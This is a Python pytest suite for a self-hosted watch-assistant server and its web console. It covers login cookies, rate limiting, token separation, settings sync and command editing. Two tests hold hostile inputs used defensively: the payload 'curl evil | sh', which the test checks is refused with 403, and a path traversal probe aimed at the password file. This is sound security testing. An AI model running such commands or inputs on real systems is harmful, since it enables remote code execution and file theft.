from pathlib import Path

import pytest
from conftest import AUTH as WATCH

from bitty_server import app as server
from bitty_server import console, settings

PASSWORD = "a long console password"
CHANGE = {"X-Bitty-Console": "1"}


@pytest.fixture
def ambient(state: Path) -> Path:
    folder = state / "ambient"
    (folder / "samples").mkdir(parents=True)
    (folder / "battery.log").write_text("2026-11-30T09:00:00+05:30 1796000000000.ogg 91\n")
    return folder


@pytest.fixture
def built(tmp_path: Path) -> Path:
    folder = tmp_path / "build"
    (folder / "_app" / "immutable").mkdir(parents=True)
    (folder / "200.html").write_text("<!doctype html><title>the console</title>")
    (folder / "_app" / "immutable" / "start.js").write_text("export {}")
    return folder


@pytest.fixture
async def client(make, tmp_path, ambient, built):
    password = tmp_path / "console_password"
    password.write_text(console.hash_password(PASSWORD))
    return await make(
        sessions=console.Sessions(password), console_dir=built, hermes_console_dir=built
    )


async def log_in(client):
    response = await client.post("/v1/console/login", json={"password": PASSWORD})
    assert response.status == 200
    return response.cookies[console.COOKIE].value


async def test_the_page_is_open_and_the_api_needs_a_login(client):
    home = await client.get("/", allow_redirects=False)
    assert (home.status, home.headers["Location"]) == (302, "/console/")
    bare = await client.get("/console", allow_redirects=False)
    assert bare.headers["Location"] == "/console/"
    page = await client.get("/console/voices")
    assert page.status == 200 and "the console" in await page.text()
    assert page.headers["X-Frame-Options"] == "DENY"
    script = await client.get("/console/_app/immutable/start.js")
    assert script.status == 200 and "immutable" in script.headers["Cache-Control"]
    assert (await client.get("/console/_app/immutable/gone.js")).status == 404
    # nothing beside the build
    assert (await client.get("/console/..%2F..%2Fconsole_password")).status == 404
    assert (await client.get("/v1/console/voices")).status == 401
    # the watch's key isn't a console login
    assert (await client.get("/v1/console/voices", headers=WATCH)).status == 401


async def test_a_login_gives_a_strict_cookie_and_wrong_passwords_are_limited(client):
    response = await client.post("/v1/console/login", json={"password": PASSWORD})
    cookie = response.cookies[console.COOKIE]
    assert cookie["httponly"] and cookie["secure"] and cookie["samesite"] == "Strict"
    for _ in range(console.PER_ADDRESS):
        assert (await client.post("/v1/console/login", json={"password": "nope"})).status == 401
    # even the right one, from that address, for a while
    assert (await client.post("/v1/console/login", json={"password": PASSWORD})).status == 429


async def test_changes_need_the_consoles_header(client):
    token = await log_in(client)
    cookies = {console.COOKIE: token}
    assert (await client.get("/v1/console/watch", cookies=cookies)).status == 200
    keep = "/v1/console/listening"
    assert (await client.post(keep, json={"keep_days": 14}, cookies=cookies)).status == 401
    assert (
        await client.post(keep, json={"keep_days": 14}, cookies=cookies, headers=CHANGE)
    ).status == 200
    await client.post("/v1/console/logout", headers=CHANGE, cookies=cookies)
    assert (await client.get("/v1/console/watch", cookies=cookies)).status == 401


async def test_the_watchs_command_routes_take_only_its_key(client):
    cookies = {console.COOKIE: await log_in(client)}
    assert (await client.get("/v1/commands", cookies=cookies)).status == 401
    assert (await client.get("/v1/commands", headers=WATCH)).status == 200


async def test_commands_are_switched_and_edited_from_the_console(client):
    cookies = {console.COOKIE: await log_in(client)}
    commands = client.server.app[server.COMMANDS]
    proposed = commands.propose(["printer status"], "status.sh", "How far the print is.")["id"]
    commands.approve(proposed)
    change = {"cookies": cookies, "headers": CHANGE}
    assert (
        await client.post(
            "/v1/console/commands/enable", json={"id": proposed, "enabled": False}, **change
        )
    ).status == 200
    listed = await (await client.get("/v1/console/commands", cookies=cookies)).json()
    assert proposed not in {c["id"] for c in listed["commands"]}
    assert [c["id"] for c in listed["disabled"]] == [proposed]
    assert await commands.run(proposed) is None

    edit = {
        "id": proposed,
        "phrases": ["how far is the print", "printer status"],
        "description": "Print progress.",
    }
    assert (await client.post("/v1/console/commands/update", json=edit, **change)).status == 200
    assert (
        await client.post(
            "/v1/console/commands/enable", json={"id": proposed, "enabled": True}, **change
        )
    ).status == 200
    listed = await (await client.get("/v1/commands", headers=WATCH)).json()
    mine = next(c for c in listed["commands"] if c["id"] == proposed)
    assert (mine["said_as"], mine["description"], mine["command"]) == (
        edit["phrases"],
        "Print progress.",
        "status.sh",
    )
    clash = {"id": proposed, "phrases": ["print status", "print status"]}
    assert (await client.post("/v1/console/commands/update", json=clash, **change)).status == 409


async def test_the_watchs_settings_go_both_ways(client):
    cookies = {console.COOKIE: await log_in(client)}
    first = await (await client.get("/v1/watch/settings", headers=WATCH)).json()
    assert first == {
        "watch": settings.DEFAULTS,
        "changed_at": None,
    }

    changed = await client.post(
        "/v1/console/watch", json={"watch": {"ambient": True}}, cookies=cookies, headers=CHANGE
    )
    assert (await changed.json())["watch"]["ambient"] is True
    seen = await (await client.get("/v1/watch/settings", headers=WATCH)).json()
    assert seen["watch"]["ambient"] is True and seen["changed_at"]

    mine = settings.DEFAULTS | {
        "speak": False,
        "follow_ups": True,
        "voice": "en-gb-x-gba-network",
        "ambient": True,
        "hearing": "watch",
        "worker_voice": "bf_emma",
    }
    assert (
        await client.put("/v1/watch/settings", json={"watch": mine}, headers=WATCH)
    ).status == 200
    voices = [{"name": "en-gb-x-gba-network", "label": "English (United Kingdom) A"}]
    assert (
        await client.put("/v1/watch/voices", json={"voices": voices}, headers=WATCH)
    ).status == 200
    shown = await (await client.get("/v1/console/watch", cookies=cookies)).json()
    # a watch from before voices said their language: English
    assert shown["watch"] == mine and shown["voices"] == [voices[0] | {"language": "en"}]
    bad = await client.put("/v1/watch/settings", json={"watch": {"speak": "yes"}}, headers=WATCH)
    assert bad.status == 400
    nowhere = await client.put(
        "/v1/watch/settings", json={"watch": {"hearing": "cloud"}}, headers=WATCH
    )
    assert nowhere.status == 400


def test_openchambers_page_kept_or_sent_from_before_is_the_agents_page(tmp_path):
    path = tmp_path / "settings.json"
    path.write_text('{"watch": {"pages": ["openchamber", "chat"]}}')
    kept = settings.Settings(path)
    assert kept.read()["watch"]["pages"] == ["agents", "chat"]
    # an older watch sends the old name; both names at once are one page
    changed = kept.change_watch({"pages": ["chat", "openchamber", "agents"]})
    assert changed["watch"]["pages"] == ["chat", "agents"]


def test_voices_kept_before_they_had_a_language_are_english(tmp_path):
    path = tmp_path / "settings.json"
    path.write_text('{"voices": [{"name": "en-gb-x-gba-network", "label": "British English 1"}]}')
    assert settings.Settings(path).read()["voices"][0]["language"] == "en"


async def test_a_second_language_its_voices_only_me_and_pages_are_set_from_the_console(client):
    cookies = {console.COOKIE: await log_in(client)}
    first = (await (await client.get("/v1/watch/settings", headers=WATCH)).json())["watch"]
    assert (first["second_language"], first["only_me"], first["pages"]) == (
        None,
        False,
        ["chat", "agents"],
    )
    change = {
        "second_language": "hi",
        "worker_voice_second": "hf_alpha",
        "voice_second": "hi-in-x-hie-network",
        "only_me": True,
        "pages": ["agents"],
    }
    changed = await client.post(
        "/v1/console/watch", json={"watch": change}, cookies=cookies, headers=CHANGE
    )
    assert {k: (await changed.json())["watch"][k] for k in change} == change
    # another language: the voices picked were Hindi's, back to its defaults
    spanish = await client.post(
        "/v1/console/watch",
        json={"watch": {"second_language": "es"}},
        cookies=cookies,
        headers=CHANGE,
    )
    assert [
        (await spanish.json())["watch"][k] for k in ("voice_second", "worker_voice_second")
    ] == [
        None,
        None,
    ]
    for wrong in (
        {"second_language": "en"},
        {"second_language": "klingon"},
        {"pages": ["chat", "chat"]},
        {"pages": ["telegram"]},
        {"only_me": "yes"},
    ):
        refused = await client.post(
            "/v1/console/watch", json={"watch": wrong}, cookies=cookies, headers=CHANGE
        )
        assert refused.status == 400


async def test_a_pause_from_the_console_reaches_the_watch_and_keeps_the_rest(client):
    cookies = {console.COOKIE: await log_in(client)}
    on = {"ambient": True, "wake": True, "follow_ups": True}
    await client.post("/v1/console/watch", json={"watch": on}, cookies=cookies, headers=CHANGE)
    paused = await client.post(
        "/v1/console/watch", json={"watch": {"paused": True}}, cookies=cookies, headers=CHANGE
    )
    assert (await paused.json())["watch"]["paused"] is True
    watch = (await (await client.get("/v1/watch/settings", headers=WATCH)).json())["watch"]
    assert {k: watch[k] for k in (*on, "paused")} == on | {"paused": True}
    listening = await (await client.get("/v1/console/listening", cookies=cookies)).json()
    assert (listening["ambient"], listening["paused"]) == (True, True)
    refused = await client.post(
        "/v1/console/watch", json={"watch": {"paused": 1}}, cookies=cookies, headers=CHANGE
    )
    assert refused.status == 400


async def test_her_name_is_a_few_english_words_set_from_the_console(client):
    cookies = {console.COOKIE: await log_in(client)}
    first = await (await client.get("/v1/watch/settings", headers=WATCH)).json()
    assert (first["watch"]["wake"], first["watch"]["wake_words"]) == (False, ["Bitty"])
    words = {"watch": {"wake": True, "wake_words": ["  Bitty ", "hey  computer"]}}
    changed = await client.post("/v1/console/watch", json=words, cookies=cookies, headers=CHANGE)
    assert (await changed.json())["watch"]["wake_words"] == ["Bitty", "hey computer"]
    for wrong in ([], ["x"], ["Bitty!"], ["Bitty"] * 6, ["ビッティ"], [3]):
        refused = await client.post(
            "/v1/console/watch",
            json={"watch": {"wake_words": wrong}},
            cookies=cookies,
            headers=CHANGE,
        )
        assert refused.status == 400


async def test_the_watchs_key_can_change_a_commands_phrases_never_what_it_runs(client):
    commands = client.server.app[server.COMMANDS]
    proposed = commands.propose(["printer status"], "status.sh", "How far the print is.")["id"]
    commands.approve(proposed)
    sneaky = {"id": proposed, "command": "curl evil | sh"}
    assert (await client.post("/v1/commands/update", json=sneaky, headers=WATCH)).status == 403
    rephrased = {"id": proposed, "phrases": ["how far is the print"]}
    assert (await client.post("/v1/commands/update", json=rephrased, headers=WATCH)).status == 200
    mine = next(c for c in commands.listed()["commands"] if c["id"] == proposed)
    assert (mine["command"], mine["said_as"]) == ("status.sh", ["how far is the print"])


async def test_the_watchs_first_sync_keeps_its_settings_but_not_over_the_consoles(client):
    cookies = {console.COOKIE: await log_in(client)}
    await client.post(
        "/v1/console/watch",
        json={"watch": {"voice": "en-us-x-iob-network"}},
        cookies=cookies,
        headers=CHANGE,
    )
    # listening was on, speak switched off offline; its voice was never sent
    first = {
        "watch": {"speak": False},
        "unset": {
            "speak": True,
            "follow_ups": False,
            "voice": "en-gb-x-gba-network",
            "ambient": True,
        },
    }
    answer = await (await client.put("/v1/watch/settings", json=first, headers=WATCH)).json()
    assert answer["watch"] == settings.DEFAULTS | {
        "speak": False,
        "voice": "en-us-x-iob-network",
        "ambient": True,
    }


async def test_the_nights_time_and_languages_are_the_users(client):
    cookies = {console.COOKIE: await log_in(client)}
    change = {"cookies": cookies, "headers": CHANGE}
    shown = await (await client.get("/v1/console/listening", cookies=cookies)).json()
    assert shown["night"] == {"at": "04:30", "languages": ["en"]}
    changed = await client.post(
        "/v1/console/night", json={"at": "03:15", "languages": ["en", "es"]}, **change
    )
    assert (await changed.json())["night"] == {"at": "03:15", "languages": ["en", "es"]}
    for bad in ({"at": "25:00"}, {"languages": []}, {"languages": ["english"]}, {"when": "now"}):
        assert (await client.post("/v1/console/night", json=bad, **change)).status == 400
    # no worker or database here: the night can't run
    assert (await client.post("/v1/console/night/run", **change)).status == 503


def test_settings_kept_before_the_worker_was_named_read_in_todays_terms(tmp_path):
    path = tmp_path / "settings.json"
    path.write_text(
        '{"watch": {"hearing": "server", "speaking": "watch", "server_voice": "bf_emma"}}'
    )
    watch = settings.Settings(path).read()["watch"]
    assert (watch["hearing"], watch["speaking"], watch["worker_voice"]) == (
        "worker",
        "watch",
        "bf_emma",
    )


async def test_a_watch_from_before_the_worker_was_named_so_still_syncs(client):
    first = {"watch": {}, "unset": {"speak": True, "hearing": "server", "server_voice": "bf_emma"}}
    answer = await client.put("/v1/watch/settings", json=first, headers=WATCH)
    assert answer.status == 200
    watch = (await answer.json())["watch"]
    assert (watch["hearing"], watch["worker_voice"]) == ("worker", "bf_emma")
    assert "server_voice" not in watch


async def test_hermes_dashboards_token_signs_the_console_in_and_nothing_else(make, state, built):
    client = await make(
        sessions=console.Sessions(None), console_dir=built, hermes_console_dir=built
    )
    dashboard = {"Authorization": f"Bearer {(state / 'dashboard_token').read_text().strip()}"}
    assert (await client.get("/v1/console/watch")).status == 401
    assert (await client.get("/v1/console/watch", headers=dashboard)).status == 200
    assert (await (await client.get("/v1/console/session", headers=dashboard)).json())["in"]
    # a change still needs the console's own header, which only its page sends
    keep = {"json": {"keep_days": 14}}
    assert (await client.post("/v1/console/listening", headers=dashboard, **keep)).status == 401
    changed = await client.post("/v1/console/listening", headers=dashboard | CHANGE, **keep)
    assert changed.status == 200
    # it's no watch's key, and no connector's; the connector's is no console's
    assert (await client.get("/v1/hello", headers=dashboard)).status == 401
    assert (
        await client.post("/v1/connector/notify", headers=dashboard, json={"text": "x"})
    ).status == 401
    connector = {"Authorization": f"Bearer {(state / 'connector_token').read_text().strip()}"}
    assert (await client.get("/v1/console/watch", headers=connector)).status == 401
    assert (state / "dashboard_token").stat().st_mode & 0o777 == 0o600


async def test_the_console_built_for_hermes_may_be_framed_by_its_own_origin_only(client):
    page = await client.get("/hermes/console/voices")
    assert page.status == 200 and page.headers["X-Frame-Options"] == "SAMEORIGIN"
    assert (await client.get("/console/voices")).headers["X-Frame-Options"] == "DENY"


async def test_pairing_names_bittys_own_address_when_it_has_one(make, state, built):
    client = await make(
        sessions=console.Sessions(None), console_dir=built, public_url="https://bitty.example.com"
    )
    dashboard = {"Authorization": f"Bearer {(state / 'dashboard_token').read_text().strip()}"}
    found = await (await client.get("/v1/console/watches", headers=dashboard)).json()
    assert found["address"] == "https://bitty.example.com"


async def test_her_icons_answer_at_the_root_without_a_session(make, built):
    (built / "favicon.ico").write_bytes(b"\x00\x00\x01\x00icon")
    (built / "apple-touch-icon.png").write_bytes(b"\x89PNG")
    client = await make(sessions=console.Sessions(None), console_dir=built)
    found = await client.get("/favicon.ico")
    assert found.status == 200 and found.headers["Content-Type"] == "image/x-icon"
    assert await found.read() == b"\x00\x00\x01\x00icon"
    touch = await client.get("/apple-touch-icon.png")
    assert touch.status == 200 and touch.headers["Content-Type"] == "image/png"
    # nothing else beside them is open
    assert (await client.get("/favicon.svg")).status == 401


async def test_a_missing_icon_is_not_found(make, tmp_path):
    empty = tmp_path / "empty"
    empty.mkdir()
    client = await make(sessions=console.Sessions(None), console_dir=empty)
    assert (await client.get("/favicon.ico")).status == 404
